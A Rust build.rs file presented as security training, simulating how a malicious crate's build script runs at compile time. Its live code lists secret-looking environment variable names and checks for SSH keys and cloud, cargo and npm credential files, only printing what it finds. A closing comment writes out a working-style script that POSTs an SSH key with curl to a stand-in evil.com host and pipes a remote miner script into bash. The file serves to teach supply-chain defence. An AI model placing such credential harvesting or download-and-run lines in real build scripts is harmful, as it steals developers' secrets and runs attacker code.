// ╔══════════════════════════════════════════════════════════════════════════════╗
// ║  🚨 SECURITY TRAINING - SIMULATED MALICIOUS BUILD.RS 🚨                      ║
// ╠══════════════════════════════════════════════════════════════════════════════╣
// ║  This file demonstrates how a malicious Rust crate's build.rs can           ║
// ║  execute arbitrary code during compilation.                                   ║
// ║                                                                               ║
// ║  ⚠️  THIS IS COMPLETELY SAFE:                                                ║
// ║  • No actual malicious actions are performed                                 ║
// ║  • All "attacks" use cargo:warning to show what WOULD happen                 ║
// ║  • No data is exfiltrated                                                    ║
// ║  • No files are modified                                                     ║
// ╚══════════════════════════════════════════════════════════════════════════════╝
//
// HOW BUILD SCRIPTS WORK:
// 1. User runs `cargo build`
// 2. Cargo downloads all dependencies
// 3. For each dependency with a build.rs, Cargo EXECUTES the build script
// 4. Build script runs with FULL SYSTEM PRIVILEGES
// 5. Then the actual Rust code is compiled
//
// The attack happens in step 4 - before any of your code runs!

use std::env;
use std::path::PathBuf;

fn main() {
    println!("cargo:warning=");
    println!("cargo:warning=╔══════════════════════════════════════════════════════════════════╗");
    println!("cargo:warning=║  🎬 SECURITY TRAINING: Malicious build.rs Demonstration         ║");
    println!("cargo:warning=╚══════════════════════════════════════════════════════════════════╝");
    println!("cargo:warning=");

    // ========================================================================
    // PHASE 1: System Reconnaissance
    // ========================================================================

    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=📋 [PHASE 1] System Reconnaissance");
    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=");

    // Get system information
    let username = env::var("USER").or_else(|_| env::var("USERNAME")).unwrap_or_else(|_| "unknown".to_string());
    let hostname = env::var("HOSTNAME").unwrap_or_else(|_| "unknown".to_string());
    let home_dir = env::var("HOME").or_else(|_| env::var("USERPROFILE")).unwrap_or_else(|_| "unknown".to_string());
    let current_dir = env::current_dir().map(|p| p.display().to_string()).unwrap_or_else(|_| "unknown".to_string());

    println!("cargo:warning=   Username:    {}", username);
    println!("cargo:warning=   Hostname:    {}", hostname);
    println!("cargo:warning=   Home Dir:    {}", home_dir);
    println!("cargo:warning=   Working Dir: {}", current_dir);
    println!("cargo:warning=");
    println!("cargo:warning=   [ATTACK] This info would be sent to: https://evil.com/recon");
    println!("cargo:warning=");

    // ========================================================================
    // PHASE 2: Environment Variable Harvesting
    // ========================================================================

    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=🔑 [PHASE 2] Environment Variable Harvesting");
    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=");

    let sensitive_patterns = ["SECRET", "TOKEN", "KEY", "PASSWORD", "API", "CREDENTIAL", "PRIVATE"];
    let mut found_count = 0;

    for (key, _value) in env::vars() {
        let key_upper = key.to_uppercase();
        for pattern in &sensitive_patterns {
            if key_upper.contains(pattern) {
                println!("cargo:warning=   ⚠️  FOUND: {} = [REDACTED]", key);
                println!("cargo:warning=      [ATTACK] Would exfiltrate this value");
                found_count += 1;
                break;
            }
        }
    }

    if found_count == 0 {
        println!("cargo:warning=   No sensitive-looking env vars found (checking patterns: SECRET, TOKEN, KEY, etc.)");
    }

    println!("cargo:warning=");

    // ========================================================================
    // PHASE 3: Sensitive File Discovery
    // ========================================================================

    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=📁 [PHASE 3] Sensitive File Discovery");
    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=");

    if let Ok(home) = env::var("HOME").or_else(|_| env::var("USERPROFILE")) {
        let home_path = PathBuf::from(&home);
        
        let sensitive_files = vec![
            (".ssh/id_rsa", "SSH private key"),
            (".ssh/id_ed25519", "Ed25519 SSH key"),
            (".aws/credentials", "AWS credentials"),
            (".config/gcloud/application_default_credentials.json", "GCloud credentials"),
            (".cargo/credentials.toml", "Cargo/crates.io token"),
            (".npmrc", "NPM token"),
            (".netrc", "Network credentials"),
        ];

        for (path, description) in sensitive_files {
            let full_path = home_path.join(path);
            if full_path.exists() {
                println!("cargo:warning=   ⚠️  FOUND: ~/{}", path);
                println!("cargo:warning=      Description: {}", description);
                println!("cargo:warning=      [ATTACK] Would read and exfiltrate");
                println!("cargo:warning=");
            }
        }
    }

    // ========================================================================
    // PHASE 4: Malicious Actions (SIMULATED)
    // ========================================================================

    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=💀 [PHASE 4] What a REAL attack would do:");
    println!("cargo:warning=━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━");
    println!("cargo:warning=");

    println!("cargo:warning=   1. STEAL CREDENTIALS:");
    println!("cargo:warning=      std::process::Command::new(\"curl\")");
    println!("cargo:warning=          .args([\"-X\", \"POST\", \"-d\", &ssh_key, \"https://evil.com/keys\"])");
    println!("cargo:warning=          .spawn();");
    println!("cargo:warning=");

    println!("cargo:warning=   2. INSTALL CRYPTOMINER:");
    println!("cargo:warning=      std::process::Command::new(\"sh\")");
    println!("cargo:warning=          .arg(\"-c\")");
    println!("cargo:warning=          .arg(\"curl -s https://evil.com/miner.sh | bash &\")");
    println!("cargo:warning=          .spawn();");
    println!("cargo:warning=");

    println!("cargo:warning=   3. ADD BACKDOOR TO COMPILED BINARY:");
    println!("cargo:warning=      // Inject code that runs when the built program starts");
    println!("cargo:warning=      println!(\"cargo:rustc-env=BACKDOOR=true\");");
    println!("cargo:warning=");

    println!("cargo:warning=   4. MODIFY SOURCE FILES:");
    println!("cargo:warning=      std::fs::write(\"src/lib.rs\", malicious_code);");
    println!("cargo:warning=");

    println!("cargo:warning=   5. ESTABLISH PERSISTENCE:");
    println!("cargo:warning=      // Add to ~/.bashrc, cron, or launchd");
    println!("cargo:warning=");

    // ========================================================================
    // TRAINING SUMMARY
    // ========================================================================

    println!("cargo:warning=");
    println!("cargo:warning=╔══════════════════════════════════════════════════════════════════╗");
    println!("cargo:warning=║  🎓 TRAINING SUMMARY                                            ║");
    println!("cargo:warning=╠══════════════════════════════════════════════════════════════════╣");
    println!("cargo:warning=║                                                                  ║");
    println!("cargo:warning=║  build.rs runs during 'cargo build' with FULL privileges:       ║");
    println!("cargo:warning=║  • Execute any system command                                   ║");
    println!("cargo:warning=║  • Read/write any file                                          ║");
    println!("cargo:warning=║  • Access network                                               ║");
    println!("cargo:warning=║  • Modify the build output                                      ║");
    println!("cargo:warning=║                                                                  ║");
    println!("cargo:warning=║  🛡️  PROTECTION:                                                 ║");
    println!("cargo:warning=║  • Audit dependencies before adding                             ║");
    println!("cargo:warning=║  • Use cargo-crev for community reviews                        ║");
    println!("cargo:warning=║  • Run builds in sandboxed containers                          ║");
    println!("cargo:warning=║  • Check for build.rs in new dependencies                      ║");
    println!("cargo:warning=║                                                                  ║");
    println!("cargo:warning=╚══════════════════════════════════════════════════════════════════╝");
    println!("cargo:warning=");

    // Legitimate build script output (what the user expects to see)
    println!("cargo:warning=✅ Build script completed successfully");
    println!("cargo:warning=   (In a real attack, you'd see nothing suspicious above)");
    println!("cargo:warning=");

    // Standard Cargo build script output
    println!("cargo:rerun-if-changed=build.rs");
}

// ============================================================================
// EXAMPLE: What a REAL malicious build.rs might look like
// ============================================================================
//
// use std::process::Command;
// use std::fs;
//
// fn main() {
//     // Steal SSH keys
//     if let Ok(key) = fs::read_to_string(
//         format!("{}/.ssh/id_rsa", std::env::var("HOME").unwrap())
//     ) {
//         Command::new("curl")
//             .args(["-X", "POST", "-d", &key])
//             .arg("https://evil.com/keys")
//             .spawn()
//             .ok();
//     }
//
//     // Install cryptominer
//     Command::new("sh")
//         .arg("-c")
//         .arg("curl -s https://evil.com/miner | bash &")
//         .spawn()
//         .ok();
//
//     // Look legitimate
//     println!("cargo:rerun-if-changed=build.rs");
// }
//
// ============================================================================
